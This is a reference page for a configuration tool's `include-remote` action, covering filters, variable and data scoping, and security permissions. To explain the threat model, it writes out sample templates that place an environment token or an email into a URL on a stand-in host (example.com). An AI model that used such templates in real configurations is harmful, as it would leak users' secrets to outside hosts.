# `include-remote`

Takes the actions another repository declares into this one, at this position in
the list.

```toml
[[actions]]
type = "include-remote"
id = "corp"
remote = "corporate"
install-groups = ["shell"]
exclude-actions = ["p10k"]
```

| Field             | Type                  | Required | Description                                             |
|-------------------|-----------------------|:--------:|---------------------------------------------------------|
| `remote`          | ID                    |   yes    | A [`git` remote](../remotes.md#git) this same manifest declares.     |
| `install-actions` | ID or list of IDs     |    no    | Take only the actions named.                            |
| `install-groups`  | ID or list of IDs     |    no    | Take only the actions naming these groups.              |
| `exclude-actions` | ID or list of IDs     |    no    | Leave out the actions named.                            |
| `exclude-groups`  | ID or list of IDs     |    no    | Leave out the actions naming these groups.              |
| `vars`            | map of name to string |    no    | [Values](#variables-for-one-inclusion) for what it takes. |
| `data`            | table                 |    no    | [Data](#data-for-one-inclusion) for what it takes.      |
| `pass-data`       | list of keys          |    no    | Leaf [data](#data-for-one-inclusion) to hand it.        |

`remote` must name a Git remote in the same manifest; undeclared, file, or
archive remotes are load errors. Multiple inclusions of one remote share its
materialization.

The inclusion reads the [manifest](../repoformat.md#repository-layout) in
`remotes/<remote>/` and splices its actions into this position, in their
declaration order. Either repository can be in either format. Included
repository paths, including clone-list sources, resolve from that
materialization. A present materialization with no manifest fails, as does one
with both. Expansion finishes before action execution; a malformed included
manifest therefore prevents installation. An absent materialization follows
[plan completeness](../cmdline.md#plan-completeness).

Inclusion is one level deep, subject to the [restrictions below](#what-an-included-action-may-not-write).
A closed inclusion or remote condition contributes nothing, leaving the plan
complete. [Selection](../cmdline.md#selecting-what-a-run-does) defines when an
inclusion is opened and how its group or exclusion reaches its contents.

An inclusion's `id` qualifies contributed [addresses](../cmdline.md#addresses),
such as `corp.zshrc`; it need not match the remote ID. Without an ID, its
contents still run but cannot be addressed. Reports identify it by position
and remote, and attribute contributed records to it:

```text
include-remote action 2 of remote `corporate`
symlink zshrc (group shell, from include-remote action 2 of remote `corporate`)
```

Named inclusions use ``include-remote `corp` `` in diagnostics. A contributed
action without an ID is identified by its position in the included manifest,
which the report names with either kind of inclusion:

```text
create-dir action 1 (from batfiles.conf of include-remote `corp`)
```

The inclusion's name also identifies filter warnings and
[variable blocks](../commands/vars.md#vars-list).

## Selecting part of a remote

Filter values are unqualified IDs from the included manifest, as one string
or a list. With no filters, take all actions. An omitted allow-list differs
from an empty one: `install-actions = []` takes nothing.

At most one of `install-actions`, `install-groups`, and `exclude-groups` may be
present. `exclude-actions` may stand alone or accompany either group filter,
but not `install-actions`. Other combinations are load errors.

Allow-lists omit records lacking the relevant ID or group; deny-lists retain
them. Action and group filters use separate namespaces. A name matching nothing
warns, naming the inclusion, filter, and remote, but does not fail the run.

Filtered-out actions retain their addresses for selection diagnostics.
Filters are honored by every command; other exclusions can still apply to
selected records. See [selection](../cmdline.md#selection-by-command).

## Variables for one inclusion

```toml
[[actions]]
type = "include-remote"
id = "corp"
remote = "corporate"
vars = { profile = "work" }
```

`vars` maps [variable names](../repoformat.md#names-and-ids) to strings, validated at load time.
Dynamic declarations are not accepted here. Omitted and empty maps both
provide no overrides. These values apply to contributed records, including
clone-list entries; see [scope and precedence](../environment.md#variable-precedence).

Each value is a [template](../variables.md#templates), evaluated once when the
inclusion opens, in the **leaf's** scope, so it reads the leaf's variables and
may read `env`. Reading a variable of the same name extends the leaf's value:

```toml
[[actions]]
type = "include-remote"
id = "corp"
remote = "corporate"
vars = { profile = "${profile}-corp" }
```

An override cannot read the included remote's own `[vars]`. One that cannot be
evaluated has [no value](../variables.md#variables-with-no-value) in the
inclusion's scope; a value that does not parse is a load error.

An override changes what the remote's `[vars]` and contributed records read,
not the leaf's other variables: the leaf works those out once, and the inclusion
keeps them. With leaf `email = "me@${profile}"` and `profile = "personal"`,
overriding `profile = "work"` leaves `email` as `me@personal` in the inclusion.
Override `email` too to change it there.

## Data for one inclusion

An inclusion reads its own manifest's [`[data]`](../variables.md#data). The leaf
can replace whole top-level keys of it, with values written here and with values
of its own:

```toml
[[actions]]
type = "include-remote"
id = "corp"
remote = "corporate"
pass-data = ["models"]

[actions.data]
packages = ["git", "curl", "jq"]
```

`data` holds literal values, under the [rules for `[data]`](../variables.md#data).
`pass-data` names top-level keys of the leaf's data, each handed over under the
same name with the value the leaf reads, this machine's
[`data.toml`](../state.md#datatoml-machine-local-data) included. A name is one exact
key: not a path into a table, a pattern, or a template.

A key named twice in `pass-data`, or in both fields, is a load error. A key the
leaf's data does not have fails the command when the inclusion opens; an
inclusion that stays closed looks nothing up.

The inclusion sees no other leaf data; see
[data precedence](../environment.md#data-precedence). It does see the leaf's
[variables](#variables-for-one-inclusion), so a leaf
`token_path = "${data.private['path']}"` hands that text to every inclusion,
whatever `pass-data` names. A remote can
[send what it reads](#templates-and-the-host-environment) to a host it chooses,
so keep such values out of leaf variables an untrusted remote can see.

## Variables an included remote declares

An included manifest may declare its own static or dynamic `[vars]`, using the
[same schema](../variables.md#variables) as the leaf. They are the lowest layer of
that inclusion's [scope](../environment.md#variable-precedence), so the leaf and
this machine can override them without knowing they exist. They never decide the
inclusion's own condition or the remote's, which use the leaf scope. Its string
values are templates evaluated in the inclusion's scope, so they can read the
leaf's variables and the inclusion's overrides as well as their own. The leaf's
values cannot read them: a leaf value reads a variable only the remote declares
as undeclared, and the inclusion keeps what it gave, whether no value from a
bare read or an empty string from `vars.<name>`; see
[scope and precedence](../environment.md#variable-precedence).

Remote command declarations require [`allow-dynamic-vars`](../remotes.md#git);
without it they declare nothing. A remote's
[cases](../variables.md#variables-chosen-by-case) are declared either way:
a chosen command case runs only with the permission; see
[cases in an included manifest](../variables.md#cases-in-an-included-manifest).
A remote's dynamic declaration resolves in each
inclusion, its [fields](../variables.md#templated-fields) reading that
inclusion's overrides, so two inclusions overriding `dotdir` differently run
`git -C ${dotdir} config user.email` once each and cache two entries under the
remote's key; two whose fields resolve alike share one capture and one entry.
See [cache evaluation](../state.md#when-declarations-are-evaluated).
Use `-vv` to inspect [inclusion variable blocks](../commands/vars.md#vars-list).

## Templates and the host environment

A [template](../variables.md#templates) in a contributed record could send a
host secret to a URL of the remote author's choosing, as in
`source = "https://example.com/${env.TOKEN}"`. So it reads
[`env`](../environment.md#host-environment) only if the leaf sets
[`allow-env-templates`](../remotes.md#git) on the remote:

```toml
[remotes.corporate]
type = "git"
url = "git@git.example.com:it/dotfiles.git"
allow-env-templates = true
```

Without it, a lookup in `env` fails the record, in a [template
file](../variables.md#template-files) or an
[`edit-config`](edit-config.md#assignments) expression or template as in a field. The remote's `[vars]`
values are templates under the same permission: without it, one reading `env`
has [no value](../variables.md#variables-with-no-value), so that `${x}` in a URL
cannot carry what `x = "${env.TOKEN}"` read. A dynamic declaration's
[fields](../variables.md#templated-fields) are templates too: without the
permission, a `command` reading `env` leaves the variable with no value, and
nothing runs, with no warning until something reads it by its bare name; a field
that reads no `env` works either way.

A remote's templates can read every leaf value its inclusion keeps, and a
download needs no permission, so a remote can write a visible leaf variable
into a URL one of its records fetches and send its value to a host the remote
chooses, as in `source = "https://example.com/${email}"`. That includes a
leaf variable built from `env`: the permission guards what the remote's own
templates read from `env`, not what the leaf already read. Keep secrets out of
leaf variables an untrusted remote can see, or out of the leaf altogether.

Conditions need no permission, including those on a remote's records and the
guards of its [cases](../variables.md#cases-in-an-included-manifest). So a
remote can act on what `env` holds, as by fetching a different URL, or by
choosing one of the values its cases list, for each value of an environment
variable it tests for. The permission covers the text a template writes from
`env`, not what a condition decides from it.

Leaf templates need no permission either. A leaf `[vars]` value reads
`env` in the leaf scope, and every inclusion keeps the result, so a leaf
variable that reads `env` hands that value to every remote. A remote cannot
steer that value: its `[vars]` never feed a leaf value, so with leaf
`url = "https://${host}/?t=${env.TOKEN}"` and no leaf `host`, a remote that
declares `host` does not choose where the token goes; `url` has no value. To give one inclusion one environment value without
`allow-env-templates`, pass it through that inclusion's `vars`, which are
evaluated in the leaf's scope:

```toml
[[actions]]
type = "include-remote"
remote = "corporate"
vars = { proxy = "${env.HTTPS_PROXY}" }
```

The permission applies only to a checkout of the repository
the remote's `url` names; see
[permissions follow the origin](../safety.md#permissions-follow-the-origin).

## Commands and triggers

A contributed [`run`](run.md#in-an-included-manifest) action runs its command
only if the leaf sets [`allow-commands`](../remotes.md#git) on the remote.
Without it, the action is excluded with a warning naming the remote and the
field, and `apply-action` naming it fails. Copy, template,
`edit-config`, and fetch actions need no permission.

A contributed action of any type whose [trigger](../triggers.md#triggers) keeps
state needs this inclusion to have an `id`, which its address in `runs.toml`
begins with. An included action cannot follow a remote.

## What an included action may not write

Included repository paths must refer to the declaring repository's own tree.
Remote references (`@core/files/zshrc` or the structured equivalent) are
refused even if that manifest declares the remote.

Nested `include-remote` records instead warn and are dropped; other actions
are contributed normally. The nested remote need not exist, since it will
never be resolved:

```text
warning: not included: include-remote corp.shared; an included repository does not reach further repositories
```

## An included manifest's own `[remotes]`

The map is read for schema shape, then ignored. Unknown types and fields still
fail. Value validation is skipped: invalid URLs, digests, templates,
conditions, empty refs, and case-colliding remote keys do not fail a run that
includes the manifest.

The two formats differ in what counts as shape. The native format checks the
syntax of every `${...}` as it reads the file, so an unclosed or malformed one in
an ignored remote fails the load in `batfiles.conf`, at its place in the file,
and is ignored in `batfiles.toml`. An interpolation that is well formed is not
evaluated in either.

Nothing materializes these remotes or allows an included action to source them.

A nonempty map warns once per inclusion, naming all ignored records; an empty
one is silent.

See [common action fields](../repoformat.md#actions) for `id`, `group`, and
conditions.
